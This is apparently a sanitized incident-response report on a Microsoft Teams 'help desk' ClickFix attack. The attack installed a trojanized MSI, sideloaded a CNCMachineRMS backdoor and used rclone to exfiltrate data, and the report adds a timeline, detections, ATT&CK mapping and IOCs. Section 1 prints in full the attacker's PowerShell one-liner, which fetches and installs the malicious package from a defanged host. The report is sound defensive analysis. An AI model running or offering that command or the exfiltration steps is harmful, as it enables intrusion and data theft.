---
id: teams-clickfix-sideload-rclone
title: "Teams ClickFix to a Sideloaded Backdoor and rclone Exfiltration"
summary: "A fake help desk on Teams, a ClickFix paste, a trojanized file-search installer, and 2.7 GB uploaded with rclone seven hours later."
category: DFIR
date: 2026-10-05
tags: [clickfix, social-engineering, dll-sideload, rat, delivery-chain, windows, malware, cncmachinerms, rclone]
---

# Teams ClickFix to a Sideloaded Backdoor and rclone Exfiltration

*Sanitized: no client-identifying details. IOCs shared for defensive use.*

## TL;DR

- An external "help desk" account on Teams coached a user into pasting a PowerShell one-liner that installed a trojanized FileLocator Index Manager MSI.
- Static analysis traced a post-signing patched vendor DLL (`ConfigUILib.dll`) to `apiModel.dll`, which XOR-decodes shellcode from `LibraryPipelines.wav` and loads a CNCMachineRMS implant from `Compress.db`.
- Seven hours later, the operator dropped `rclone` (and two renamed `iclone.exe` builds) and uploaded ~2.7 GB to IDrive e2; Defender DLP named 334 files (32 tagged exfiltrated), and all 334 were scoped as potentially exposed.
- Defender alerted in seconds and the SOC isolated the host 36 minutes after the first high-severity alert; scoping found no lateral movement beyond the workstation.

```
CLASS   : Teams social engineering -> DLL sideload -> rclone exfiltration
VECTOR  : External Teams "help desk" -> PowerShell ClickFix MSI install
IMPLANT : CNCMachineRMS (patched ConfigUILib.dll -> WAV shellcode -> Compress.db)
C2      : 91.92.33[.]24:443 (HTTPS) / s3.us-central-1.idrivee2[.]com (exfil)
IMPACT  : ~2.7 GB uploaded via rclone (334 DLP-named files scoped; no lateral movement)
TTC     : 7 h to exfiltration | 36 min from high-severity alert to isolation
```

## Attack Chain

<!-- chain -->

```
External Teams "help desk" → user pastes PowerShell one-liner
  → hxxps://justchillbahrein[.]com/Secure-PDFDiamond.zip → msiexec /i
  → IndexManager.exe (signed) → ConfigUILib.dll (patched after signing)
  → apiModel.dll reads LibraryPipelines.wav, waits 62 s, runs shellcode
  → runtime opens Compress.db → script: Run key + task, loads implant
  → HTTPS to 91.92.33[.]24:443 → T+6 h discovery → rclone → IDrive e2
```

## Analysis

### 1. Teams lure and trojanized MSI install

An external account posing as the help desk messaged the user about seven minutes before execution. Two `net group /dom` lookups ran in PowerShell right beforehand, suggesting live coaching (inferred from alert telemetry; chat logs were not available). The user then pasted:

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -Command "$url='hxxps://justchillbahrein[.]com/Secure-PDFDiamond.zip'; $zip=Join-Path $env:TEMP 'Secure-PDFDiamond.zip'; $dir=Join-Path $env:TEMP 'unpack'; Invoke-WebRequest $url -OutFile $zip -UseBasicParsing; Expand-Archive $zip -DestinationPath $dir -Force; $msi=Get-ChildItem $dir -Filter *.msi -Recurse | Select-Object -First 1; Start-Process msiexec.exe -ArgumentList '/i', $msi.FullName,'/norestart' -Wait; Remove-Item $zip,$dir -Recurse -Force"
```

The MSI unpacked 23 binaries (~54 MB) to `%LOCALAPPDATA%\Programs\FileLocator Index Manager\` and launched the signed `IndexManager.exe`. Two minutes later `IndexManager.exe` connected to `91.92.33[.]24:443` and queried public DNS-over-HTTPS resolvers directly, bypassing corporate DNS logs. A Run key (`FL Smart Index Manager`) appeared at T+4 min and a matching scheduled task at T+16 min. Defender blocked a persistence behavior at T+5 min, yet the backdoor still restarted at next sign-in.

### 2. Patched DLL, WAV shellcode, and CNCMachineRMS

Initial triage pointed to `RegisterIdr.dll`, but static analysis showed five attacker components in the MSI and a different entry point. Recomputing Authenticode digests confirmed `IndexManager.exe` and `SearchLib.dll` match their signatures while `ConfigUILib.dll` was patched after signing to import the unsigned `apiModel.dll` (no runtime image-load event was captured, so the runtime path is assessed from the binaries and host telemetry).

In Ghidra, `apiModel.dll` spawns a thread on load, reads 341,475 bytes from offset `0x30cea` of `LibraryPipelines.wav`, XOR-decodes them (reproducing the decoder in Python dropped entropy from 7.39 to 5.54 and yielded x64 code with a standard function prologue), sleeps 62 seconds, and executes the buffer via `EnumSystemCodePagesW` using an RWX allocation helper in `RegisterIdr.dll`.

The decoded stage opens `Compress.db` (1,128 entries) and runs a script that re-creates the Run key every 150 seconds and the scheduled task every 875 seconds before loading a 1.58 MB implant. That 62 s + 150 s / 875 s schedule matches the observed T+4 min and T+16 min persistence events and likely explains why persistence recovered after Defender's T+5 min block. Decrypting `CNCMachineRMS\tasks` from the implant—along with the script syntax, DoH trio, and container layout—matches public LevelBlue SpiderLabs and Huntress reporting on the **CNCMachineRMS** framework (no public actor attribution; a leaked MSI build path `CRATER_HOMEDIR\hryak_packages_x64` had no public hits).

### 3. Discovery, rclone exfiltration, and containment

After six quiet hours, a shell ran `net use`, `net view` against a file server, and `ipconfig /all`, and the backdoor dropped `rclone.exe` into `%USERPROFILE%\Music\`. Its first run triggered a high-severity exfiltration alert within the same second and was stopped by Defender at T+7 h 3 min. The operator swapped in two renamed builds (`iclone.exe`, flagged by Defender for mismatched original filenames), configuring an IDrive e2 remote via `rclone config create` and running `copy` with `--include` filters for documents, email, databases, and backups.

Two 15-minute windows moved 0.7 GB and 2.0 GB over the user's home ISP (off-VPN, visible only to the endpoint). Defender DLP named 334 files and tagged 32 as exfiltrated; because byte totals alone cannot prove which subset left, all 334 were scoped as potentially exposed. The SOC isolated the host at T+7 h 36 min, reset user credentials, and blocked all indicators; scoping confirmed no lateral movement or additional credential theft.

## Timeline

T is the moment the pasted command ran.

```
T−7 to T−2 min   Teams message from the "help desk"; two net group /dom lookups
T+0              Pasted one-liner installs the MSI
T+2 min          First HTTPS connection to the C2 IP; DoH lookups
T+4 / T+5 min    Run key written; Defender blocks a persistence behavior (low)
T+16 min         Scheduled task created
T+6 h 20 min     net use, net view, ipconfig /all
T+6 h 57 min     rclone.exe dropped
T+7 h            First rclone run; high-severity alert; Defender stops it at T+7 h 3 min
T+7 h 7 min      Renamed iclone.exe runs; a second build is swapped in at T+7 h 26 min
T+7 h 36 min     SOC isolates the machine
Next day         Backdoor restarts at sign-in; the isolated host makes no C2 connection
```

## Open Questions

- **Exact exfiltrated file list:** Byte volume (2.7 GB) and DLP telemetry cannot establish the complete file set on their own; file server audit logs would be needed to narrow it further, and downstream access to the uploaded bucket is unknown.
- **Implant gate config:** The C2 IP came from telemetry; the gate configuration wasn't recovered from the binaries and should reside in `client_local_settings.bin` beside `IndexManager.exe` if still on disk.

## Detection

- **Renamed `rclone` binaries:** Alert when a binary's original filename metadata is `rclone.exe` while running under another name (here `iclone.exe`).
- **Staged `rclone` exfiltration:** `rclone` invoked from a user profile folder (`Music`) with `config create` followed by `copy --include` filters.
- **Non-browser DoH lookups:** Non-browser processes (`IndexManager.exe`) connecting to public DoH resolvers (`dns[.]google`, `cloudflare-dns[.]com`, `dns[.]quad9[.]net`).
- **Unexpected DLL loads by `IndexManager.exe`:** Image loads of unsigned `apiModel.dll` or `RegisterIdr.dll`.
- **Self-healing persistence loops:** A Run key or scheduled task that reappears within minutes of deletion—terminate the host process before cleaning persistence.

## ATT&CK

| ID | Technique | Where |
|----|-----------|-------|
| T1566.003 | Phishing: Spearphishing via Service | External Teams "help desk" |
| T1204.004 | User Execution: Malicious Copy and Paste | Pasted one-liner |
| T1574.001 | Hijack Execution Flow: DLL | Patched `ConfigUILib.dll` loads `apiModel.dll` |
| T1027 | Obfuscated Files or Information | XOR-encoded WAV, hashed APIs, encrypted strings |
| T1620 | Reflective Code Loading | Shellcode and implant run from memory |
| T1497.003 | Virtualization/Sandbox Evasion: Time Based Checks | 62-second wait |
| T1547.001 | Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder | `FL Smart Index Manager` |
| T1053.005 | Scheduled Task/Job: Scheduled Task | `FL Smart Index Manager` |
| T1071.001 | Application Layer Protocol: Web Protocols | HTTPS C2, DoH |
| T1567.002 | Exfiltration Over Web Service: Exfiltration to Cloud Storage | rclone to IDrive e2 |

## IOCs

### Network

```
justchillbahrein[.]com / 93.157.138[.]177         Payload host
hxxps://justchillbahrein[.]com/Secure-PDFDiamond.zip
91.92.33[.]24:443                                 C2, contacted by IndexManager.exe
s3.us-central-1.idrivee2[.]com / 76.8.23[.]66     Upload endpoint (IDrive e2, S3-compatible)
dns[.]google, cloudflare-dns[.]com, dns[.]quad9[.]net   Legitimate DoH resolvers: the signal is the process, not the domain
```

### Hashes

```
Secure-PDFDiamond.msi       1103f25776348f38cd606f98f1b0d802f4c800b2b9942d58a83b94883d23b1cb
RegisterIdr.dll             fd2b72d1a59a2c1d9d5d231f646153efe2a8ca981a37609b5d726d6c6f0cdeab
apiModel.dll                4337f8c12c0ec3aae176e3d0d3b655643384167a18d1189d227580430ccbf0d8
PCS-CakeSM.dll              29c9bf11242858897de488fa28c1fa96a134ba46a9b49af0024728a56ce12975
ConfigUILib.dll (patched)   03497e8aa5627f4f7df7414051cc395a6c09813d64a554df16af64e21ac9d1d7
LibraryPipelines.wav        f5c2846239a2d6143bc0686f68161284eb728b53fe756c00c418c4364b87df0a
Compress.db                 181b024e65858d9d7fb1ef110eb554791fd60436906248cd51e62d8598c66d34
stage 2 (decoded WAV)       9f03b58b46253bb533104b38257b867bf60a9318f51e1471e17b2a7fa12dfe9b
stage 3 script (UTF-16)     bc99f99aa030e5da809aeb9ab01b4b782311c0f7471efe5a49a365031e2a4ee4
implant ("input")           8f6dbc8f53b181da32a02e5c1a49d026ad225f72d2a646e66248aa3ffdd5449e
rclone.exe                  033eee51c9ad47c2de2624b6674d355274bcd6cf0027a5f85db4437ba24ae81c
iclone.exe (1st)            22f62fa53abf6c30e0e36acc41eebb90af8ee6072001e846fa13cfc3077f6ed7
iclone.exe (2nd)            4779b229343510429eddd4a8e3cad028a2b395cb7e6c05c588525df2c98143df
```

`IndexManager.exe` is a legitimate program, so judge it by where it runs from, not by its hash.

### Host

```
%LOCALAPPDATA%\Programs\FileLocator Index Manager\   (23 executables and DLLs, plus data files)
HKCU\Software\Microsoft\Windows\CurrentVersion\Run   value "FL Smart Index Manager"
Scheduled task "FL Smart Index Manager"
<install dir>\client_local_settings.bin              implant settings, if present
%USERPROFILE%\Music\rclone.exe, iclone.exe           dropped by the backdoor
MSI: Author/Manufacturer "Scene Group Limited", WiX 3.14.1.8722, ARPSYSTEMCOMPONENT=1
MSI UpgradeCode {139848DF-83F5-4634-B845-A35FF780FA46}
DLLs compiled: 2026-09-24 16:31 UTC (apiModel.dll, RegisterIdr.dll, PCS-CakeSM.dll)
Build path leaked in a log inside the MSI:
  F:\work\old\mal\CRATER_HOMEDIR\hryak_packages_x64\indexmanager\IndexManager.exe
Window name in the implant: xcrt_shutdown_monitor_window
Decrypted implant string: CNCMachineRMS\tasks
Storage container key: 0x72f07779 (1,128 entries)
```
